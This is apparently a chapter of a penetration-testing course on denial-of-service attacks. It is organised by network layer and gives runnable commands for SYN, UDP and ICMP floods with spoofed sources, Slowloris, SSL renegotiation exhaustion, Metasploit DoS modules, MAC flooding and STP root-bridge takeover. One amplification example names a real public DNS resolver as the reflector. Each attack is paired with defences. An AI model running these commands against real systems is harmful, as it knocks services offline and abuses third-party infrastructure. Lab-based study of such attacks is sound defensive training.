# 12 — Denial of Service (DoS / DDoS)

Denial of Service attacks disrupt availability — the third pillar of the CIA triad. They exhaust resources (bandwidth, CPU, memory, connections) so legitimate users cannot access a service.

> **Legal Warning:** DoS testing must only be performed in an isolated lab or against systems you own with written authorization. Attacking any public internet resource is illegal.

---

## OSI Layer Context

| Layer | Relevance |
|-------|-----------|
| **L7 Application** | HTTP flood, Slowloris (connection exhaustion), DNS amplification |
| **L6 Presentation** | SSL/TLS exhaustion (THC-SSL-DOS) |
| **L5 Session** | TCP session table exhaustion |
| **L4 Transport** | SYN flood, UDP flood, TCP RST injection |
| **L3 Network** | ICMP flood (Ping of Death, Smurf), IP fragmentation |
| **L2 Data Link** | MAC flooding (switch CAM table overflow), STP attacks |
| **L1 Physical** | Physical cable disconnection, RF jamming |

---

## Logical Order

```
1. Understand the target's normal traffic baseline
2. Identify attack surface: exposed ports, services, rate limits
3. Test L2 → L7 from lowest to highest layer
4. Measure impact: response time degradation, availability loss
5. Test mitigations (rate limiting, SYN cookies, etc.)
6. Document: attack type, traffic rate, impact, mitigation effectiveness
```

---

## Tools

### hping3 — Packet Crafting / Flood Testing

```bash
# ICMP ping flood
sudo hping3 -1 --flood --rand-source 192.168.56.102
# -1: ICMP, --flood: max speed, --rand-source: randomize source IP

# SYN flood (TCP)
sudo hping3 -S --flood --rand-source -p 80 192.168.56.102
# -S: SYN flag, -p 80: target port 80

# UDP flood
sudo hping3 -2 --flood --rand-source -p 53 192.168.56.102
# -2: UDP

# Single packet with custom size
sudo hping3 -1 -c 1 --data 1000 192.168.56.102
# Ping of Death variant: oversized ICMP

# Land attack (source = destination)
sudo hping3 -S -a 192.168.56.102 192.168.56.102 -p 80
# -a: spoof source IP same as destination

# Traceroute with UDP
sudo hping3 --traceroute -V -1 192.168.56.102

# ACK flood (bypass stateless firewalls)
sudo hping3 -A --flood --rand-source -p 80 192.168.56.102

# Stop: CTRL+C
# Monitor impact: watch the target's CPU/network during the test
```

**OSI Layer:** L3, L4  
**Weakness exposed:** Stateless firewall bypass, SYN backlog exhaustion, ICMP rate limits  
**Defense:** SYN cookies; rate limiting on ICMP; stateful firewall with connection tracking

---

### Slowloris — Low-Rate HTTP Exhaustion

```bash
# Install
sudo apt install slowhttptest -y

# Slowloris attack — holds connections open with partial HTTP headers
slowhttptest -c 1000 -H -g -o /tmp/slowloris -i 10 -r 200 -t GET \
  -u http://192.168.56.102 -x 24 -p 3
# -c 1000: 1000 connections
# -H: Slowloris (headers)
# -i 10: send data every 10s
# -r 200: 200 connections/sec
# -p 3: consider DoS if 3 consecutive connect failures

# Slow POST (R-U-Dead-Yet)
slowhttptest -c 1000 -B -g -o /tmp/slowpost -i 110 -r 200 \
  -t POST -u http://192.168.56.102/dvwa/login.php -x 24 -p 3

# View real-time graph (HTML output)
# -g generates a time-series HTML chart

# Check if Apache is down
curl -s --max-time 5 http://192.168.56.102 || echo "Target down"
```

**OSI Layer:** L7 (HTTP), L5 (session holding)  
**Weakness exposed:** Apache/Nginx with no connection timeout or max connection limit  
**Defense:** `RequestReadTimeout` in Apache; Nginx `client_header_timeout`; connection limits; WAF

---

### LOIC / HOIC (Educational Only)

```bash
# LOIC (Low Orbit Ion Cannon) — installed as loic in some Kali repos
# Primarily a Windows GUI tool — run via Wine in Kali:
sudo apt install wine -y
wine LOIC.exe

# GUI: set IP/URL, port, attack method (HTTP/TCP/UDP), threads → Fire

# HOIC (High Orbit Ion Cannon) — boosts with HTTP randomization
# Also wine-based
wine HOIC.exe
```

**OSI Layer:** L4, L7  
**Weakness exposed:** Unprotected web servers against HTTP flood  
**Defense:** CDN (Cloudflare/Akamai) absorbs L7 floods; rate limiting; geo-blocking

---

### THC-SSL-DOS — SSL Renegotiation Exhaustion

```bash
# SSL renegotiation is 15x more expensive for server than client
thc-ssl-dos 192.168.56.102 443 --accept
# Sends hundreds of renegotiation requests per second

# Modern servers patch against this:
# Check: OpenSSL with renegotiation rate limiting
```

**OSI Layer:** L6 (TLS handshake), L4 (TCP)  
**Weakness exposed:** Unpatched SSL/TLS implementations with no renegotiation limit  
**Defense:** Disable client-initiated renegotiation; rate limit TLS handshakes

---

### Metasploit — DoS Auxiliary Modules

```bash
msfconsole

# SYN flood auxiliary
use auxiliary/dos/tcp/synflood
set RHOSTS 192.168.56.102
set RPORT 80
set NUM 10000
run

# MS12-020 (Windows RDP DoS — Blue Screen)
use auxiliary/dos/windows/rdp/ms12_020_maxchannelids
set RHOSTS 192.168.56.102
run

# DHCP exhaustion
use auxiliary/dos/dhcp/dhcp_lease_exhaustion
set INTERFACE eth0
run

# SSL exhaustion
use auxiliary/dos/ssl/dtls_fragment_overflow
set RHOSTS 192.168.56.102
run

# DNS amplification (requires open resolver)
use auxiliary/dos/dns/dns_amp
set RHOSTS 8.8.8.8     # open resolver
set TARGET 192.168.56.102   # victim
run
```

**OSI Layer:** L3–L7 (depends on module)  
**Weakness exposed:** Unpatched services, DHCP without lease limits, open DNS resolvers  
**Defense:** Patch; DHCP snooping; disable open DNS recursion

---

### MAC Flooding — CAM Table Overflow (macof / dsniff)

```bash
# macof: floods switch CAM table with random MACs
# When CAM table is full, switch acts like a hub → all traffic broadcast to all ports
sudo macof -i eth0

# Targeted: flood to specific interface
sudo macof -i eth0 -n 50000

# Detect: switch CPU spikes, all hosts see all traffic in Wireshark
```

**OSI Layer:** L2 (MAC/CAM table)  
**Weakness exposed:** Unmanaged or unconfigured switches → passive sniffing by all hosts  
**Defense:** Port security on managed switches; limit MAC addresses per port; 802.1X authentication

---

### STP Attack (Spanning Tree Protocol)

```bash
# Yersinia — L2 attack tool
sudo yersinia -G   # GUI
# Or TUI:
sudo yersinia -I   # interactive text UI

# STP attacks:
# - Sending BPDUs claiming to be root bridge
#   → Kali becomes root → all traffic flows through it → sniff everything
# In yersinia: STP → Send CONF BPDU / Do attack Root role

# BPDU flood (also via yersinia)
# Sending_CONF_BPDU → bridge convergence storm
```

**OSI Layer:** L2 (STP BPDUs)  
**Weakness exposed:** Switches without BPDU Guard — attacker becomes root bridge  
**Defense:** BPDU Guard on access ports; Root Guard on distribution links; RPVST+

---

## Hands-On Lab Scenario

**Target:** Apache running on Metasploitable2 at 192.168.56.102 (isolated lab only)

```bash
# Step 1 — Baseline: measure normal response time
time curl http://192.168.56.102

# Step 2 — Slowloris attack
slowhttptest -c 500 -H -g -o /tmp/slow_test \
  -i 10 -r 100 -t GET -u http://192.168.56.102 -x 24 -p 3

# Step 3 — In another terminal: check availability
while true; do time curl -s --max-time 5 http://192.168.56.102 > /dev/null; sleep 2; done

# Step 4 — SYN flood (observe with netstat on target)
# On target:
ssh msfadmin@192.168.56.102 "watch -n1 'netstat -an | grep SYN_RECV | wc -l'"

# On Kali:
sudo hping3 -S --flood --rand-source -p 80 192.168.56.102

# Step 5 — Observe and document:
# - Response time degradation (seconds)
# - SYN_RECV queue growth
# - Apache max connections reached

# Step 6 — Test mitigation: add SYN cookie / rate limit to target
# On Metasploitable: sudo sysctl -w net.ipv4.tcp_syncookies=1
# Re-run Step 4 and compare

# Step 7 — MAC flood (on isolated L2 switch/lab)
sudo macof -i eth0
# Observe in Wireshark — if switch "fails open" you see all traffic
```

---

## Security Weaknesses Summary

| Weakness | Impact | Mitigation |
|----------|--------|-----------|
| No SYN cookies | SYN backlog exhausted in seconds | `net.ipv4.tcp_syncookies=1`; stateful firewall |
| No connection timeout (Slowloris) | 500 connections = Apache down | `RequestReadTimeout`; Nginx connection limits |
| No rate limiting on HTTP | HTTP flood overwhelms server | WAF rate rules; CDN (Cloudflare) |
| CAM table overflow (MAC flood) | Switch becomes hub → passive sniff | Port security; max MAC per port |
| No BPDU Guard | STP root election attack → all traffic flows through attacker | BPDU Guard on access ports |
| Open DNS resolver | DNS amplification DDoS (1:50+ amplification) | Disable recursion for external IPs |
| No upstream scrubbing | No defense against volumetric DDoS | CDN / DDoS scrubbing service (Cloudflare, Akamai, AWS Shield) |
